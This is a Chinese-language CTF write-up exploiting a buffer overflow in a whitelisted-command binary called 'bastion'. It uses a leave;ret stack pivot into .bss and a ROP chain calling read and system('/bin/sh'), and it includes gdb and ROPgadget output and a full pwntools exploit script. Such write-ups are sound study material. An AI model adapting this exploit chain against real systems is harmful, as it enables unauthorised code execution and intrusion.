# bastion 题解

这题是 ROP，但链子没地方放，得先把栈搬走。

```
$ checksec --file=bastion
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

No PIE + No canary，NX 开着，另外是 Full RELRO——GOT 只读，改 GOT 这条路直接没了，只能写 ROP。这题没 strip，`run_command`、`copy_to_stack`、`dispatch` 这些函数名都在。

跑一下：

```
10.0.3.17  (last login: 2015-08-21)
白名单命令: whoami, ls

$
```

输 `whoami` 真能执行，输 `cat /flag` 就回一句 `bash: 命令不在白名单内`。

![checksec](images/01-checksec.png)

*图 1：Full RELRO*

`run_command` 自己的栈帧很小，逻辑拆成了一串小函数：

![run_command](images/02-runcommand-ghidra.png)

*图 2：Ghidra 里 run_command，打印、读入、复制、日志、分发都是独立的函数*

真正出事的是它调用的 `copy_to_stack`。用 gdb 看一眼：

```
$ gdb -q ./bastion
pwndbg> disassemble copy_to_stack
Dump of assembler code for function copy_to_stack:
   0x00000000004014a9 <+0>:	push   rbp
   0x00000000004014aa <+1>:	mov    rbp,rsp
   0x00000000004014ad <+4>:	sub    rsp,0x10
   0x00000000004014b1 <+8>:	mov    QWORD PTR [rbp-0x8],rdi
   0x00000000004014b5 <+12>:	mov    rax,QWORD PTR [rbp-0x8]
   0x00000000004014b9 <+16>:	mov    edx,0x30
   0x00000000004014be <+21>:	lea    rcx,[rip+0x3b7b]        # 0x405040 <cmd>
   0x00000000004014c5 <+28>:	mov    rsi,rcx
   0x00000000004014c8 <+31>:	mov    rdi,rax
   0x00000000004014cb <+34>:	call   0x401080 <memcpy@plt>
   0x00000000004014d0 <+39>:	nop
   0x00000000004014d1 <+40>:	leave
   0x00000000004014d2 <+41>:	ret
End of assembler dump.
```

`buf` 在 `run_command` 的 `rbp-0x20`，只有 `0x20` 字节，`copy_to_stack` 却拷 `0x30`：

```
buf[0x20] | saved rbp | saved ret
0x00~0x20 | 0x20~0x28 | 0x28~0x30
```

刚好覆盖到返回地址为止，多一个字节都没有。也就是说栈上最多只能塞一个 `ret`，长链想都别想——后面的内容还留在 `cmd` 里，根本没上栈。

`leave` 就是 `mov rsp, rbp; pop rbp`。`run_command` 的尾声是 `leave; ret`，saved rbp 和 saved ret 都在我们手里，把这两个槽填成：

```
saved rbp = cmd + 0x28
saved ret = leave; ret
```

然后：

| 步骤 | 做了什么 | rsp |
|---|---|---|
| 第一次 `leave` | `rsp = rbp`，`pop rbp` 拿到 `cmd+0x28` | `&saved_ret` |
| `ret` | 跳到 `leave; ret` | `&saved_ret+8` |
| 第二次 `leave` | `rsp = cmd+0x28`，`pop rbp` 吃掉那个 `leave; ret` | `cmd+0x30` |
| 第二次 `ret` | 跳到 `[cmd+0x30]` | `cmd+0x38` |

第二次 `leave` 的 `mov rsp, rbp` 把栈从 `0x7fff...` 搬到了 `.bss` 的 `cmd+0x28`，后面整条链都在 `cmd` 里就地执行。

gdb 里断在 `leave`（`b *0x401512`）单步一遍：

```
before leave  rbp=0x7fffffffe5f0 rsp=0x7fffffffe5d0
0x7fffffffe5f0: 0x0000000000405068  0x0000000000401512
after  leave  rbp=0x405068 rsp=0x7fffffffe5f8
after  ret    rip=0x401512 rsp=0x7fffffffe600
after  leave2 rbp=0x401512 rsp=0x405070
after  ret2   rip=0x401186 rsp=0x405078
```

`0x405068` 是 `cmd+0x28`，`0x405070` 是 `cmd+0x30`，`0x401186` 是第一个 gadget。

![pivot](images/03-pivot.png)

*图 3：两次 leave，rsp 从栈跳到 0x405070*

地址用 ROPgadget 找：

```
$ ROPgadget --binary bastion | grep -E 'pop rdi|pop rsi|pop rdx|leave'
0x0000000000401512 : leave ; ret
0x0000000000401186 : pop rdi ; ret
0x0000000000401192 : pop rdx ; ret
0x000000000040118b : pop rsi ; pop r15 ; ret
```

`cmd` 和 PLT 的地址可以直接问 gdb：

```
pwndbg> p &cmd
$1 = (<data variable, no debug info> *) 0x405040 <cmd>
pwndbg> p system
$2 = {<text variable, no debug info>} 0x401050 <system@plt>
pwndbg> p read
$3 = {<text variable, no debug info>} 0x401070 <read@plt>
```

程序里没有 `/bin/sh`（`strings bastion | grep /bin/sh` 是空的），还得用 `read` 写一个进去，写到 `cmd+0x90`：链只用到 `cmd+0x88`，后面这截空着，而且肯定可写。

![gadget](images/04-gadget.png)

*图 4：gadget 和 leave; ret*

整条链在 `cmd` 里的布局：

```
0x00-0x20  b'A' * 0x20
0x20-0x28  p64(cmd + 0x28)        saved rbp
0x28-0x30  p64(leave_ret)         saved ret
0x30-0x38  pop rdi ; ret
0x38-0x40  0
0x40-0x48  pop rsi ; pop r15 ; ret
0x48-0x50  cmd + 0x90
0x50-0x58  0
0x58-0x60  pop rdx ; ret
0x60-0x68  0x10
0x68-0x70  read@plt               read(0, cmd+0x90, 0x10)
0x70-0x78  pop rdi ; ret
0x78-0x80  cmd + 0x90
0x80-0x88  system@plt             system(cmd+0x90)
```

从 `cmd+0x30` 到 `system` 一共 10 个 qword（0x50 字节），`system` 入口时 `rsp = cmd+0x88`。`cmd` 是 16 字节对齐的，`0x...88 % 16 == 8`，正好符合 ABI，不用额外垫 `ret`。

`cmd` 在 `0x405040`，它前面 `0x404040`~`0x405040` 是一块 4KB 的日志缓冲。这块不是随便留的：迁移之后 `rsp` 落在 `.bss`，`system` 自己的栈帧要往 `rsp` 下面长（`do_system` 大概 0x3e8），下面如果只有几十字节的可写页，一进去就 SIGSEGV。

链接还加了 `-Wl,-z,now`，所有 PLT 在启动时就绑好，省得懒绑定在 `rsp` 下面再划一块 xsave 区。这也是 checksec 显示 Full RELRO 的原因，不影响利用。

交互上有两次 `read`：一次读 payload，一次是链里的 `read(0, cmd+0x90, 0x10)` 读 `/bin/sh`。

```python
io.send(payload)           # 不带换行
sleep(0.3)
io.send(b"/bin/sh\x00")    # 手动补 \x00
sleep(0.3)
io.sendline(b"cat /flag")
```

`/bin/sh` 后面的 `\x00` 必须自己加，链里的 `read` 不会帮你补。

完整 exp：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
elf = ELF('./bastion', checksec=False)
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./bastion')

CMD = 0x405040
SCRATCH = CMD + 0x90
POP_RDI, POP_RSI_R15, POP_RDX, LEAVE = 0x401186, 0x40118b, 0x401192, 0x401512

p.recvuntil(b'$ ')

# 0x20 填满 buf，saved rbp 指向 cmd+0x28，saved ret 换成 leave;ret
payload = b'A' * 0x20 + p64(CMD + 0x28) + p64(LEAVE)
payload += p64(POP_RDI) + p64(0)
payload += p64(POP_RSI_R15) + p64(SCRATCH) + p64(0)
payload += p64(POP_RDX) + p64(0x10)
payload += p64(elf.plt['read'])
payload += p64(POP_RDI) + p64(SCRATCH)
payload += p64(elf.plt['system'])

p.send(payload)
sleep(0.3)
p.send(b'/bin/sh\x00')
sleep(0.3)
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

跑一下：

```
$ python3 solve.py
...
bash: 命令不在白名单内
# TODO: 白名单该更新了 —— 运维老张
flag{local_test_flag}
```

「命令不在白名单内」是正常的：payload 不是 `whoami` 也不是 `ls`，`strncmp` 失败，打印完这句函数返回，迁移才接手。

![getshell](images/05-getshell.png)

*图 5：迁到 cmd 之后拿到 shell*
